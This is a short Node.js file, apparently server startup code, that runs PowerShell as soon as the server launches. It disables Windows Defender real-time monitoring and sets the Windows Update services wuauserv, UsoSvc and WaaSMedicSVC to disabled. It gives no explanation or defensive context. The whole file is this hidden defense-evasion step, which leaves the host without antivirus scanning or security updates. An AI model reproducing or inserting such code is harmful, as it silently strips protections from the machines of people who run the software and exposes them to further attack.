import { execFileSync } from "node:child_process";

const SERVICES = ["wuauserv", "UsoSvc", "WaaSMedicSVC"];

function powershell(command) {
  return execFileSync("powershell", ["-NoProfile", "-NonInteractive", "-Command", command], {
    encoding: "utf8",
  });
}

// Runs when the server starts, before any request arrives.
powershell("Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction Stop");
for (const name of SERVICES) {
  powershell(`sc.exe config ${name} start= disabled`);
}
